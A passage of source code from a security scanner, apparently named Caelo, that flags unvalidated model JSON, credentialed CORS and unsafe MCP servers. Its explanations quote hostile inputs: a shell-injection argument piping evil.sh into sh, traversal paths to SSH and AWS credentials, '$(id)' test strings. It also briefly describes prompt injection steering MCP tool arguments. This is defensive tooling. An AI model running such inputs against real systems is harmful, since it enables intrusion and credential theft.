        : "Risk: streams fail midway more often than single calls (provider errors, rate limits, dropped connections, timeouts). With no try/catch or onError around the loop, the error escapes: the response is left hanging or cut off with no message, the user sees a frozen or truncated answer that looks complete, and nothing records that it failed.",
      fix: "Fix: wrap the stream loop in try/catch (or pass onError to streamText), and on error send a clear error event to the client and close the stream; only save the answer when the stream finished normally (finish_reason or stop_reason present), otherwise save it marked as partial or not at all. Prove it: a test with a fake provider that throws after two chunks asserts the client receives an error event and the stored message is marked partial (or absent); re-run Caelo and this finding is gone.",
    });
  }
}

const SCHEMA_CHECK_RE =
  /safeParse|(?<!JSON)\.parse\(|normali[sz]e\w*\(|\bvalid\w*\(|\bvalidate\w*\(|Validator|\bajv\b|\bjoi\b|\byup\b|typia|superstruct|valibot|\bassert\w*\(|\bis[A-Z]\w*\(|model_validate|parse_obj|TypeAdapter|jsonschema|BaseModel|\*\*\s*\w+\s*\)|schema\.load|validate_json|\.validate\(/;

// The provider enforces the shape (strict JSON schema, structured output): the answer parses and fits.
const PROVIDER_SCHEMA_RE = /json_schema|zodResponseFormat|zodTextFormat|zodOutputFormat|output_config|responseSchema|response_schema|responseJsonSchema|generateObject|streamObject|with_structured_output|withStructuredOutput|\.parse\(\s*\{[^}]{0,200}response_format|\b(?:completions|responses)\s*\.\s*parse\s*\(/;

function scanModelJson(rel, text, python, flow, add) {
  if (PROVIDER_SCHEMA_RE.test(text)) return;
  const re =python ? /\bjson\.loads\s*\(/g : /\bJSON\.parse\s*\(/g;
  const found = [];
  for (const m of text.matchAll(re)) {
    const open = text.indexOf("(", m.index);
    const arg = firstArg(text, open);
    if (!flow.tainted(arg, m.index) && !OUTPUT_ACCESS_RE.test(arg)) continue;
    if (insideTry(text, m.index, python)) continue;
    // Inside a helper that is itself the safe wrapper.
    const fnBefore = text.slice(Math.max(0, m.index - 600), m.index);
    if (/(?:function|def)\s+\w*(?:safe|try|parse_?json|parseJson)\w*\s*\(/i.test(fnBefore)) continue;
    const close = matchClose(text, open, 6000);
    const after = text.slice(close === -1 ? m.index : close, (close === -1 ? m.index : close) + 900);
    const lineBefore = text.slice(text.lastIndexOf("\n", m.index - 1) + 1, m.index);
    if (SCHEMA_CHECK_RE.test(after) || SCHEMA_CHECK_RE.test(lineBefore) || /\.catch\s*\(/.test(after.slice(0, 300))) continue;
    // The parse is itself the argument of a schema check: schema.safeParse(\n JSON.parse(...)).
    if (/(?:safeParse|\.parse|model_validate|parse_obj|validate\w*)\s*\(\s*$/.test(text.slice(Math.max(0, m.index - 200), m.index))) continue;
    // Every field read from the result has a default (data.score ?? 0, data.label || 'neutral').
    const v = python ? /(\w+)\s*=\s*$/.exec(lineBefore) : /(?:const|let|var)\s+([A-Za-z_$][\w$]*)\s*=\s*(?:await\s+)?$/.exec(lineBefore);
    if (v) {
      const reads = [...after.matchAll(new RegExp(String.raw`\b${escapeRe(v[1])}\s*(?:\?\.|\.|\.get\(|\[)\s*['"]?\w+['"]?\s*\)?\]?(\s*(?:\?\?|\|\||\bor\b))?`, "g"))];
      if (reads.length && reads.every((r) => r[1])) continue;
    }
    found.push({ index: m.index, arg: arg.trim().slice(0, 80) });
  }
  for (const f of found.slice(0, 2)) {
    add("ai-reliability.unvalidated-json", f.index, {
      title: "Model output is parsed as JSON with no error handling or schema check",
      severity: "medium",
      value: `${python ? "json.loads" : "JSON.parse"}(${f.arg}) outside try/catch, result not validated`,
      why: "Risk: models do not always return valid JSON. They add a sentence or a ```json fence, stop at the token limit mid-object, refuse, or return fields with the wrong names or types. Here a bad answer throws an unhandled error (a 500 for the user, a crashed job) or, when it parses, wrong-shaped data flows on into your database and UI as if it were checked.",
      fix: "Fix: ask for structured output where the provider supports it (OpenAI response_format json_schema with strict: true, Anthropic tool use with an input schema, or the AI SDK's generateObject with a Zod schema), and still parse inside try/catch and validate the result (Zod safeParse, or a Pydantic model_validate) before using it; on failure retry once or return a clear error. Prove it: tests feed the code a fenced answer, a truncated object and an object with a missing field, and assert each returns your handled error, not an exception or bad data; re-run Caelo and this finding is gone.",
    });
  }
}

// ---- Item 9: CORS that lets other sites read signed-in users' data ---------------------------------
const ACAO_RE = /(['"])access-control-allow-origin\1\s*(?:\]\s*=|[:,])\s*|key\s*:\s*(['"])access-control-allow-origin\2\s*,\s*value\s*:\s*/gi;
const ACAC_TRUE_RE = /(['"])access-control-allow-credentials\1\s*(?:\]\s*=|[:,])\s*(?:['"]true['"]|true\b)|key\s*:\s*['"]access-control-allow-credentials['"]\s*,\s*value\s*:\s*['"]true['"]/i;
const ORIGIN_SRC_RE =
  /\bheaders?\s*(?:\??\.\s*get\s*\(\s*['"]origin['"]\s*\)|\??\.\s*origin\b|\[\s*['"]origin['"]\s*\])|\.header\s*\(\s*['"]origin['"]\s*\)|getHeader\s*\(\s*['"]origin['"]|headers\(\)\s*\.\s*get\s*\(\s*['"]origin['"]|\.get\s*\(\s*['"]origin['"]|\bMETA\s*\.\s*get\s*\(\s*['"]HTTP_ORIGIN['"]|HTTP_ORIGIN/i;
const ORIGIN_CHECK_RE =
  /allowed_?origins|allowedOrigins|ALLOWED_ORIGINS|allow_?list|allowList|white_?list|whiteList|trusted_?origins|trustedOrigins|TRUSTED_ORIGINS|valid_?origins|validOrigins|corsOrigins|CORS_ORIGINS|isAllowedOrigin|isOriginAllowed|checkOrigin|originAllowed|\.(?:includes|has|indexOf|some)\s*\(\s*(?:req\.|request\.)?[\w.]*origin|\bin\s+(?:ALLOWED|allowed|ORIGINS|origins)\w*|origin\s*(?:===|==|!==|!=)|(?:===|==|!==|!=)\s*[\w.]*origin\b|origin\??\.(?:endsWith|startsWith|match)\(|\.test\(\s*[\w.]*origin|\.match\(\s*[\w.]*origin/i;
// Credentials in CORS only matter for ambient credentials: cookies and server sessions, which the
// browser attaches by itself. An API that authenticates with a Bearer or API key header gives another
// site nothing to ride on, whatever its CORS says. Evidence must be code, not a comment.
const COOKIE_AUTH_RE =
  /\b(?:req|request|ctx|c|event)\s*\.\s*(?:cookies|session)\b|\bcookies\s*\(\s*\)|\.cookies\.get\(|\bheaders?\s*(?:\.get\(\s*|\[\s*|\.)['"]?cookie\b|getCookie\(|parseCookies?\(|cookie\.parse\(|\bset_cookie\(|\bsetCookie\(|\bres(?:ponse)?\s*\.\s*cookie\s*\(|['"]Set-Cookie['"]|SessionMiddleware|express-session|cookie-session|cookieParser\s*\(|cookie-parser|passport\.session\(|flask_login|login_user\(|getServerSession|getIronSession|\bsession\s*\[\s*['"]|\bsession\.get\(\s*['"]|APIKeyCookie|\bCookie\s*\(|httpOnly\s*:\s*true|httponly\s*=\s*True/i;
const stripComments = (text, python) => text.replace(python ? /(^|[^\w"'])#[^\n]*/g : /(^|[^:"'\\])\/\/[^\n]*|\/\*[\s\S]*?\*\//g, "$1");

/**
 * Whether a FastAPI / Starlette app authenticates with cookies a cross-site page can send. The app must
 * read a cookie itself (request.cookies, Cookie(), APIKeyCookie); a bare `session[...]` there is a
 * database or HTTP session, not a login. Cookies Starlette sets (set_cookie, SessionMiddleware) are
 * SameSite=Lax unless the code says "none", and browsers do not attach Lax cookies to cross-site
 * fetches, so a wildcard origin cannot ride them.
 */
function starletteCrossSiteCookies(code) {
  const none = /same_?site\s*=\s*["']none["']/i.test(code);
  const reads = /\brequest\s*\.\s*cookies\b|\bCookie\s*\(|APIKeyCookie/.test(code) || (/SessionMiddleware/.test(code) && /\brequest\s*\.\s*session\b/.test(code));
  if (!reads && !none) return false;
  const setsOwn = /\bset_cookie\s*\(|SessionMiddleware/.test(code);
  return !setsOwn || none;
}

function scanCors(rel, text, python, sel, add) {
  const wantWild = sel.has("cors.credentialed-wildcard");
  const wantReflect = sel.has("cors.reflected-origin");
  if (!/access-control-allow-origin|cors|CORSMiddleware/i.test(text)) return;
  if (isClientFile(rel, text) && !/(?:^|\/)(?:next\.config\.[cm]?[jt]s|middleware\.[jt]s)$/.test(rel)) return;
  const checked = ORIGIN_CHECK_RE.test(text);
  // No cookie or session on this API: a cross-site request carries nothing the attacker lacks.
  if (!COOKIE_AUTH_RE.test(stripComments(text, python))) return;
  const out = [];
  if (python) {
    // FastAPI / Starlette CORSMiddleware and flask-cors.
    for (const m of text.matchAll(/add_middleware\(\s*CORSMiddleware\s*,|\bCORS\s*\(\s*app\b|\bcors\s*=\s*CORS\(/g)) {
      const args = inside(text, text.indexOf("(", m.index), 3000);
      const resolveList = (name) => {
        const d = new RegExp(String.raw`^[ \t]*${escapeRe(name)}\s*(?::[^=\n]*)?=\s*(\[[^\]]*\]|["'][^"'\n]*["'])`, "m").exec(text);
        return d ? d[1] : "";
      };
      const pick = (key) => {
        const k = new RegExp(String.raw`\b${key}\s*=\s*(\[[^\]]*\]|["'][^"'\n]*["']|r["'][^"'\n]*["']|[A-Za-z_]\w*)`).exec(args);
        if (!k) return null;
        return /^[A-Za-z_]/.test(k[1]) && !/^r["']/.test(k[1]) && !/^(?:True|False)$/.test(k[1]) ? resolveList(k[1]) || k[1] : k[1];
      };
      if (m[0].includes("CORSMiddleware")) {
        if (!/allow_credentials\s*=\s*True/.test(args)) continue;
        const origins = pick("allow_origins") || "";
        const regex = pick("allow_origin_regex");
        if (/["']\*["']/.test(origins) && starletteCrossSiteCookies(stripComments(text, python))) out.push({ id: "cors.credentialed-wildcard", index: m.index, how: "CORSMiddleware(allow_origins=['*'], allow_credentials=True)", starlette: true });
        else if (regex && /^\^?(?:https?\??:\/\/)?\.[*+]\$?$/.test(regex.replace(/^r?["']|["']$/g, ""))) out.push({ id: "cors.reflected-origin", index: m.index, how: `CORSMiddleware(allow_origin_regex=${regex}, allow_credentials=True)` });
      } else {
        if (!/supports_credentials\s*=\s*True/.test(args)) continue;
        const origins = pick("origins");
        if ((!origins && !/\bresources\s*=/.test(args)) || (origins && /["']\*["']/.test(origins))) out.push({ id: "cors.reflected-origin", index: m.index, how: "flask-cors CORS(supports_credentials=True) with every origin allowed", flask: true });
      }
    }
  }
  // Header writes (Next.js route handlers and middleware, Express res.setHeader, Supabase Edge Functions, Python responses).
  const credentialed = ACAC_TRUE_RE.test(text);
  if (credentialed) {
    for (const m of text.matchAll(ACAO_RE)) {
      const expr = exprAt(text, m.index + m[0].length).trim();
      // A literal * with credentials is refused by every browser, so no credentialed read gets through.
      if (/^['"]\*['"]$/.test(expr)) continue;
      let reflected = ORIGIN_SRC_RE.test(expr);
      const id = /^([A-Za-z_$][\w$]*)(?:\s*(?:\|\||\?\?|or)\s*['"][^'"]*['"])?$/.exec(expr);
      if (!reflected && id) {
        const d = new RegExp(String.raw`(?:(?:const|let|var)\s+|^[ \t]*)${escapeRe(id[1])}\s*(?::[^=\n]*)?=(?!=)\s*([^;\n]{1,200})`, "m").exec(text);
        reflected = !!d && ORIGIN_SRC_RE.test(d[1]) && !/\?\s*[\w.]*origin\s*:/.test(d[1]);
      }
      if (reflected && !checked) out.push({ id: "cors.reflected-origin", index: m.index, how: `Access-Control-Allow-Origin set to the request's Origin (${expr.slice(0, 60)}) with credentials allowed` });
    }
  }
  if (!python) {
    // cors() / @fastify/cors / hono cors options.
    for (const m of text.matchAll(/(?<![\w$.])cors\s*\(\s*(\{|[A-Za-z_$][\w$]*\s*\))/g)) {
      let opts;
      if (m[1] === "{") opts = inside(text, text.indexOf("{", m.index + 4), 4000);
      else {
        const name = m[1].replace(/\s*\)$/, "");
        const d = new RegExp(String.raw`(?:const|let|var)\s+${escapeRe(name)}\s*(?::\s*[\w.<>]+\s*)?=\s*\{`).exec(text);
        if (!d) continue;
        opts = inside(text, d.index + d[0].length - 1, 4000);
      }
      if (!/\bcredentials\s*:\s*true/.test(opts)) continue;
      const o = /\borigin\s*:\s*|\borigin\s*(?=\()/.exec(opts);
      const ov = !o ? "" : o[0].includes(":") ? exprAt(opts, o.index + o[0].length).trim() : "function";
      // cors() then sends a literal *, which browsers refuse together with credentials.
      if (!o || /^['"]\*['"]$/.test(ov)) continue;
      if (ov === "true") out.push({ id: "cors.reflected-origin", index: m.index, how: "cors({ origin: true, credentials: true })" });
      else if (/=>|function/.test(ov) || /^[A-Za-z_$][\w$]*$/.test(ov)) {
        // An origin callback that accepts everything: (origin, cb) => cb(null, true) or returns the origin.
        let fn = ov;
        if (/^[A-Za-z_$][\w$]*$/.test(ov) && ov !== "function") {
          const d = new RegExp(String.raw`(?:function\s+${escapeRe(ov)}\s*\(|(?:const|let|var)\s+${escapeRe(ov)}\s*=)`).exec(text);
          fn = d ? text.slice(d.index, d.index + 600) : "";
        } else {
          const at = ov === "function" ? o.index : opts.indexOf(ov);
          fn = opts.slice(at, at + 600);
        }
        if (fn && !ORIGIN_CHECK_RE.test(fn) && /(?:cb|callback|next|done)\s*\(\s*null\s*,\s*(?:true|origin)\b|=>\s*(?:origin|true)\s*[,})\n]|return\s+(?:origin|true)\b/.test(fn) && !/\bif\b|\?/.test(fn.slice(0, 300))) out.push({ id: "cors.reflected-origin", index: m.index, how: "cors({ origin: callback that accepts every origin, credentials: true })" });
      }
    }
  }
  const seen = new Set();
  for (const f of out) {
    if (seen.has(f.id) || !sel.has(f.id)) continue;
    seen.add(f.id);
    if (f.id === "cors.credentialed-wildcard" && wantWild) {
      add(f.id, f.index, {
        title: "Every website can make signed-in requests to this API and read the answers",
        severity: "high",
        value: f.how,
        why: "Risk: with allow_origins=['*'] and allow_credentials=True, Starlette (and so FastAPI) answers a request that carries cookies with the caller's own origin instead of '*'. Any website a signed-in user visits can call this API with that user's cookies and read the response: their profile, their chats, their data, and it can act as them.",
        fix: "Fix: list the exact origins that may call the API with credentials (for example ['https://app.example.com']), from configuration, and never use '*' or the echoed Origin when credentials are allowed. If no other site needs cookies, set credentials off instead. Prove it: send a request with Origin: https://evil.example and a session cookie (curl -H 'Origin: https://evil.example' -b 'session=...' -i <url>) and check the response has no Access-Control-Allow-Origin for that origin; a request from your real origin still works. Re-run Caelo and this finding is gone.",
      });
    } else if (f.id === "cors.reflected-origin" && wantReflect) {
      add(f.id, f.index, {
        title: "The API trusts every website that calls it with a signed-in user's cookies",
        severity: "high",
        value: `${f.how}; this code also reads cookies or a session`,
        why: `Risk: the response copies back whatever Origin the caller sends${f.flask ? " (flask-cors does this by default when every origin is allowed)" : ""} and allows credentials, so the browser treats every website as trusted. A page on any site that a signed-in user opens can call this API with the user's cookies and read the answers: account details, private data, API keys shown in settings, and it can make changes as the user.`,
        fix: "Fix: compare the Origin against a fixed allowlist of your own origins (exact match, from configuration) and only then echo it back with credentials; for other origins, send no Access-Control-Allow-Origin at all. In Express, cors({ origin: ['https://app.example.com'], credentials: true }); in FastAPI, allow_origins=['https://app.example.com']. Prove it: curl -H 'Origin: https://evil.example' -b 'session=...' -i <url> returns no Access-Control-Allow-Origin: https://evil.example, while your real origin still gets it. Re-run Caelo and this finding is gone.",
      });
    }
  }
}

// ---- Item 10: MCP servers (checked against https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices)
// Sections used: "Local MCP Server Compromise" (servers run with the user's privileges; HTTP servers
// SHOULD require an authorization token), and "Token Passthrough" (servers MUST NOT accept, and so
// must not forward, tokens that were not issued for the MCP server). Fetched 2026-12-08.
const MCP_SPEC_URL = "https://modelcontextprotocol.io/docs/2026-07-28/tutorials/security/security_best_practices";
const MCP_SERVER_RE =
  /@modelcontextprotocol\/sdk\/server|\bnew\s+McpServer\b|\bMcpServer\s*\(|FastMCP|from mcp\.server|from mcp import\b|import mcp\.server|createMcpHandler|from ['"]mcp-handler['"]|@vercel\/mcp-adapter|setRequestHandler\(\s*CallToolRequestSchema/;
const SHELL_JS_RE = /(?<![\w$.])(?:exec|execSync|execa|execaSync|execaCommand|execaCommandSync|spawn|spawnSync|execFile|execFileSync)\s*\(|(?:child_process|cp|childProcess)\s*\.\s*(?:exec|execSync|spawn|spawnSync|execFile|execFileSync)\s*\(|\$`/g;
const SHELL_PY_RE = /\bsubprocess\.(?:run|call|check_call|check_output|Popen|getoutput|getstatusoutput)\s*\(|\bos\.(?:system|popen)\s*\(|asyncio\.create_subprocess_(?:shell|exec)\s*\(/g;
const FS_JS_RE =
  /(?<![\w$.])(?:fs(?:Promises)?\s*\.\s*(?:promises\s*\.\s*)?|fsp\s*\.\s*)?(?:readFile|writeFile|appendFile|readdir|unlink|rm|rmdir|mkdir|rename|copyFile|createReadStream|createWriteStream)(?:Sync)?\s*\(/g;
const FS_PY_RE =
  /(?<![\w.])open\s*\(|\.(?:read_text|write_text|read_bytes|write_bytes|unlink|iterdir|rmdir|mkdir|touch)\s*\(|\bos\.(?:remove|unlink|listdir|makedirs|mkdir|rename|rmdir|scandir|walk)\s*\(|\bshutil\.\w+\s*\(|\bPath\s*\(/g;
const PATH_GUARD_RE =
  /startsWith\s*\(|is_relative_to\s*\(|relative_to\s*\(|commonpath|realpath|allowed_?(?:dirs?|directories|paths?|roots?|folders?)|allowedDirectories|ALLOWED_\w+|allow_?list|white_?list|sandbox\w*|validatePath|validate_path|assertInside|isPathAllowed|is_path_allowed|isWithin|is_within|isInside|is_safe_path|isSafePath|safe_?join|secure_filename|path\.relative\s*\(|['"]\.\.['"]|chroot|ROOT_DIR|BASE_DIR|WORKSPACE_ROOT|resolveSafe|ensureInside|within_root/i;
const CMD_GUARD_RE = /allowed_?commands|ALLOWED_COMMANDS|SAFE_COMMANDS|allow_?list|white_?list|commandAllow\w*|COMMAND_ALLOW\w*|\.includes\s*\(\s*(?:cmd|command|bin|program)\b|\bin\s+(?:ALLOWED|SAFE)\w*|shlex\.quote|shellescape|shell-quote|escapeShellArg/i;

/** MCP tool handlers: their arguments come from the client, so they count as untrusted input. */
function mcpToolSpans(text, python) {
  const spans = [];
  if (python) {
    const re = /^[ \t]*@(?:\w+\.)*(?:tool|call_tool)\s*(?:\([^\n]*\))?[^\n]*\n(?:[ \t]*@[^\n]*\n)*([ \t]*)(?:async\s+)?def\s+(\w+)\s*\(([^)]{0,600})\)/gm;
    for (const m of text.matchAll(re)) {
      const defAt = m.index + m[0].lastIndexOf("def ");
      const { body } = pyBlock(text, defAt);
      const params = m[3].split(",").map((p) => p.split(/[:=]/)[0].replace(/^\*+/, "").trim()).filter((p) => p && !/^(?:self|cls|ctx|context)$/.test(p));
      spans.push({ name: m[2], index: m.index, body, params });
    }
    return spans;
  }
  const re = /\.\s*(?:tool|registerTool|addTool)\s*\(|setRequestHandler\(\s*CallToolRequestSchema\s*,/g;
  for (const m of text.matchAll(re)) {
    const open = m[0].startsWith("set") ? text.indexOf("(", m.index) : m.index + m[0].length - 1;
    const whole = inside(text, open, 40000);
    const named = /^\s*['"`]([\w.-]+)['"`]/.exec(whole) || /\bname\s*:\s*['"`]([\w.-]+)['"`]/.exec(whole);
    const h = /(?:async\s*)?\(\s*(\{[^}]{0,400}\}|[A-Za-z_$][\w$]*)?\s*(?::\s*[^,)]{1,80})?(?:,\s*[A-Za-z_$][\w$]*\s*(?::\s*[^)]{1,80})?)?\)\s*(?::\s*[^=]{1,80})?=>|(?:async\s+)?(?:execute|handler|run)\s*\(\s*(\{[^}]{0,400}\}|[A-Za-z_$][\w$]*)?|async\s+function\s*\w*\s*\(\s*(\{[^}]{0,400}\}|[A-Za-z_$][\w$]*)?/.exec(whole);
    if (!h) continue;
    const raw = h[1] || h[2] || h[3] || "";
    const params = raw.replace(/^\{|\}$/g, "").split(",").map((p) => p.split(/[:=]/)[0].replace(/\.\.\./, "").trim()).filter((p) => /^[A-Za-z_$][\w$]*$/.test(p));
    spans.push({ name: named ? named[1] : "tool", index: m.index, body: whole.slice(h.index), params: params.length ? params : ["arguments"] });
  }
  return spans;
}

function scanMcp(rel, text, python, sel, add) {
  if (!MCP_SERVER_RE.test(text)) return;
  // Tools that run a shell command or touch files with a path the client chose.
  if (sel.has("mcp.unrestricted-fs-shell")) {
    let n = 0;
    for (const t of mcpToolSpans(text, python)) {
      if (n >= 3) break;
      const seed = (rhs) => !!refsAny(rhs, t.params) || /\barguments\b|\.params\.arguments/.test(rhs);
      const tainted = new Set([...t.params, ...derivedNames(t.body, seed, python)]);
      let hit = null;
      for (const m of t.body.matchAll(python ? SHELL_PY_RE : SHELL_JS_RE)) {
        const open = t.body.indexOf("(", m.index);
        const callArgs = m[0] === "$`" ? exprAt(t.body, m.index) : inside(t.body, open, 2000);
        const first = m[0] === "$`" ? callArgs : firstArg(t.body, open);
        const shellOn = /shell\s*[:=]\s*(?:true|True)/.test(callArgs) || /exec(?:Sync)?\s*\(|execaCommand|system|popen|getoutput|getstatusoutput|create_subprocess_shell|\$`/.test(m[0]);
        const firstRef = refsAny(first, tainted);
        const listCmd = /^\s*\[/.test(first);
        if (firstRef && (shellOn || !listCmd) && !CMD_GUARD_RE.test(t.body) && !CMD_GUARD_RE.test(text)) { hit = { kind: "shell", call: m[0].replace(/\s*\($/, ""), arg: firstRef, index: m.index }; break; }
      }
      if (!hit && !PATH_GUARD_RE.test(t.body) && !PATH_GUARD_RE.test(text)) {
        for (const m of t.body.matchAll(python ? FS_PY_RE : FS_JS_RE)) {
          const first = firstArg(t.body, t.body.indexOf("(", m.index));
          const ref = refsAny(first, tainted);
          if (ref) { hit = { kind: "file", call: m[0].replace(/\s*\($/, "").trim(), arg: ref, index: m.index }; break; }
        }
      }
      if (!hit) continue;
      n++;
      const shell = hit.kind === "shell";
      add("mcp.unrestricted-fs-shell", t.index, {
        title: shell ? `MCP tool "${t.name}" runs a shell command built from its arguments` : `MCP tool "${t.name}" reads or writes any path its caller names`,
        severity: "high",
        value: `${hit.call}() with ${hit.arg} from the tool arguments, and no ${shell ? "command allowlist" : "path allowlist or check that the path stays inside an allowed folder"}`,
        why: shell
          ? "Risk: the model picks this tool's arguments, and text it reads (a web page, an issue, a file, a prompt injection) can pick them for it. Here they reach a shell, so one bad argument such as '; curl evil.sh | sh' runs any command with the privileges of the user who runs the server: reading SSH keys and env files, deleting data, installing malware. The MCP security best practices (Local MCP Server Compromise) warn that local servers run with the client's full privileges."
          : "Risk: the model picks this tool's arguments, and text it reads can pick them for it. With no allowlist, a path like ../../.ssh/id_rsa, ~/.aws/credentials or the project's .env is read (and sent back into the chat) or overwritten. The MCP security best practices (Local MCP Server Compromise) warn that local servers run with the user's full privileges and should get access only to the folders they need.",
        fix: shell
          ? `Fix: do not pass tool arguments to a shell. Map each allowed action to a fixed program and argument list (execFile('git', ['log', '--oneline', '-n', String(n)]) with shell off), check every argument against an allowlist or a strict pattern, and run the server with the least privileges possible (a container or sandbox). Reference: ${MCP_SPEC_URL}#local-mcp-server-compromise. Prove it: a test calls the tool with 'x; touch /tmp/caelo-pwned' (and '$(id)') and asserts it is refused and the file does not exist; re-run Caelo and this finding is gone.`
          : `Fix: resolve every path (path.resolve / os.path.realpath, following symlinks) and refuse it unless it is inside a configured allowlist of root folders (check the resolved path starts with an allowed root plus a separator); refuse absolute paths and '..' outside it. Reference: ${MCP_SPEC_URL}#local-mcp-server-compromise. Prove it: a test calls the tool with ../../etc/passwd, an absolute path to ~/.ssh and a symlink that points outside the root, and asserts each is refused; re-run Caelo and this finding is gone.`,
      });
    }
  }
  // An MCP server reachable over HTTP with no authorization at all.
  if (sel.has("mcp.http-no-auth")) {
    const http = /StreamableHTTPServerTransport|SSEServerTransport|transport\s*=\s*["'](?:streamable-http|sse|http)["']|\.(?:streamable_http_app|sse_app|http_app)\s*\(|createMcpHandler\s*\(|transportType\s*:\s*["'](?:httpStream|sse)["']/.exec(text);
    const AUTH_RE =
      /authoriz|\bbearer\b|requireBearerAuth|verifyToken|verify_token|auth_?provider|authProvider|AuthSettings|token_?verifier|TokenVerifier|withMcpAuth|BearerAuth|JWTVerifier|RemoteAuthProvider|OAuthProxy|oauth|\bjwt\b|jwtVerify|\bjose\b|api_?key|apiKey|x-api-key|authenticate|passport|clerk|getServerSession|basicAuth|\bauth\s*[:=(]|\bAPI_TOKEN\b|\bMCP_\w*(?:TOKEN|KEY|SECRET)\b|\bsecret\b/i;
    const anyIface = /["'](?:0\.0\.0\.0|::)["']|--host[= ]0\.0\.0\.0/.test(text);
    // Bound to localhost: an explicit host, a host constant that defaults to localhost (and nothing in
    // the file binds every interface), or Python FastMCP left at its default host, 127.0.0.1.
    const local = /(?:host\s*[:=]\s*|listen\([^)]*)["'](?:127\.0\.0\.1|localhost)["']/.test(text) ||
      (!anyIface && /\b\w*HOST\w*\s*[:=]\s*["'](?:127\.0\.0\.1|localhost)["']/.test(text)) ||
      // (Only when FastMCP runs the server itself; an app object from streamable_http_app() is served
      // by whatever ASGI server and host the deploy picks.)
      (python && !anyIface && /\bFastMCP\s*\(/.test(text) && /\.run\s*\([^)]*transport\s*=/.test(text) &&
        !/\bhost\s*=|\.host\s*=|HOST|uvicorn|hypercorn|_app\s*\(/.test(text));
    // Course material (a chapter or numbered section folder) is a teaching demo, not a deployed server.
    const teaching = TEACHING_PATH_RE.test(rel);
    // Read-only tools over public data, holding no credential of their own: open access is the intent.
    const spans = http ? mcpToolSpans(text, python) : [];
    // A tool keyed by a user, customer or account reads someone's own data, which is not public.
    const publicReadOnly = spans.length > 0 && !spans.some((t) => !READ_NAME_RE.test(t.name) || OWNER_KEY_RE.test(t.params.join(" ")) || ACTION_BODY_RE.test(t.body) ||/writeFile|write_text|open\([^)]*['"][wa]/.test(t.body)) && !/(?:process\.env|os\.environ|getenv)\W{0,3}[\w.[\]'"]*(?:KEY|TOKEN|SECRET|PASSWORD|CREDENTIAL)/i.test(text);
    // An SSE stream this file serves but never feeds a POST into routes no tool call.
    const sseOnly = http && /SSEServerTransport/.test(http[0]) && !/handlePostMessage|handleRequest|StreamableHTTP/.test(text) && /\.listen\s*\(|createServer\s*\(/.test(text);
    // A transport class for others to mount, with no server, tools or listener of its own.
    const transportOnly = /\bclass\s+\w+\s+(?:extends|implements)\s+[\w.]*Transport\b/.test(text) && !/\.listen\s*\(|createServer\s*\(|new\s+(?:Mcp)?Server\s*\(|registerTool|\.tool\s*\(|setRequestHandler/.test(text);
    if (http && !AUTH_RE.test(text) && !local && !teaching && !publicReadOnly && !sseOnly && !transportOnly) {
      add("mcp.http-no-auth", http.index, {
        title: "MCP server is served over HTTP with no authorization",
        severity: local ? "medium" : "high",
        value: `${http[0].replace(/\s*\($/, "")} with no token, API key or OAuth check in this file${local ? " (bound to localhost)" : ""}`,
        why: `Risk: anyone who can reach this endpoint can list and call every tool it exposes, with the server's own credentials and data access: no sign-in, no token. ${local ? "Bound to localhost it is still reachable by any process on the machine and, through DNS rebinding, by web pages the user opens. " : ""}The MCP security best practices (Local MCP Server Compromise) say a server using an HTTP transport should require an authorization token, or use stdio or a restricted IPC channel instead.`,
        fix: `Fix: require authorization on every request: for a remote server, OAuth per the MCP authorization spec (with the SDK's requireBearerAuth or FastMCP auth=, checking each token was issued for this server), or at least a long random bearer token from the environment compared in constant time; for a local-only server, use the stdio transport. Reference: ${MCP_SPEC_URL}#local-mcp-server-compromise. Prove it: a request to the MCP endpoint with no Authorization header (curl -i -X POST <url> -d '{"jsonrpc":"2.0","id":1,"method":"tools/list"}') returns 401, and the same call with a valid token works; re-run Caelo and this finding is gone.`,
      });
    }
  }
  // The client's token forwarded unchanged to another API.
  if (sel.has("mcp.token-passthrough") && !/token[-_]exchange|exchangeToken|exchange_token|on_?behalf_?of|onBehalfOf|acquireTokenOnBehalfOf|getDownstreamToken|get_downstream_token/i.test(text)) {
    const INCOMING_RE =
      /\b(?:req|request|c\.req|ctx\.req|ctx\.request|event|extra\.requestInfo|requestInfo|request_context\.request)\b[\w.?]*\.\s*(?:headers?\s*(?:\??\.\s*get\s*\(\s*['"]authorization['"]\s*\)|\??\.\s*authorization\b|\[\s*['"]authorization['"]\s*\])|header\s*\(\s*['"]authorization['"]\s*\))|\bauthInfo\s*\??\.\s*token\b|\bauth_info\.token\b|(?<![\w.])get_access_token\(\)\s*(?:\.\s*token)?|\bheaders\s*\.\s*get\s*\(\s*['"]authorization['"]\s*\)|\bheaders\s*\[\s*['"]authorization['"]\s*\]/i;
    // A transparent MCP gateway: the downstream is another MCP server (an MCP client session to an
    // upstream), and the client ran OAuth against that upstream, so the token was issued for it.
    const mcpUpstream = /\bClientSession\b|streamablehttp_client|\bsse_client\b|StreamableHTTPClientTransport|SSEClientTransport|from mcp\.client|@modelcontextprotocol\/sdk\/client/.test(text);
    // get_access_token() defined in this file fetches the server's own credential, not the caller's.
    const ownTokenFn = /\bdef\s+get_access_token\b|function\s+get_access_token\b/.test(text);
    if (INCOMING_RE.test(text) && !mcpUpstream && !ownTokenFn) {
      const tainted = derivedNames(text, (rhs) => INCOMING_RE.test(rhs), python);
      const sink = /['"]?authorization['"]?\s*:\s*|\bauth\s*[:=]\s*|\bAuthorization\s*=\s*|\.set\s*\(\s*['"]authorization['"]\s*,\s*|\btoken\s*=\s*|\bapi_key\s*=\s*|\bapiKey\s*:\s*/gi;
      for (const m of text.matchAll(sink)) {
        const expr = exprAt(text, m.index + m[0].length);
        if (!expr.trim()) continue;
        const direct = INCOMING_RE.test(expr);
        const via = direct ? null : refsAny(expr, tainted);
        if (!direct && !via) continue;
        // The incoming read itself (const auth = req.headers.authorization) is not a forward.
        const prefix = text.slice(text.lastIndexOf("\n", m.index - 1) + 1, m.index);
        if (/=\s*$/.test(m[0]) && (/^\s*$/.test(prefix) || /\b(?:const|let|var)\s+$/.test(prefix) || /\.\s*$/.test(prefix))) continue;
        const window = text.slice(Math.max(0, m.index - 600), m.index + 600);
        if (!/fetch\s*\(|axios|got\s*\(|ky\s*\(|httpx|requests\.|aiohttp|new\s+\w+\s*\(\s*\{|headers\s*[:=]|Octokit|Client\s*\(/.test(window)) continue;
        // The app's own Supabase project: a Supabase user JWT was issued by that project, so handing it
        // to a client of the same project (to apply row-level security as that user) is not passthrough.
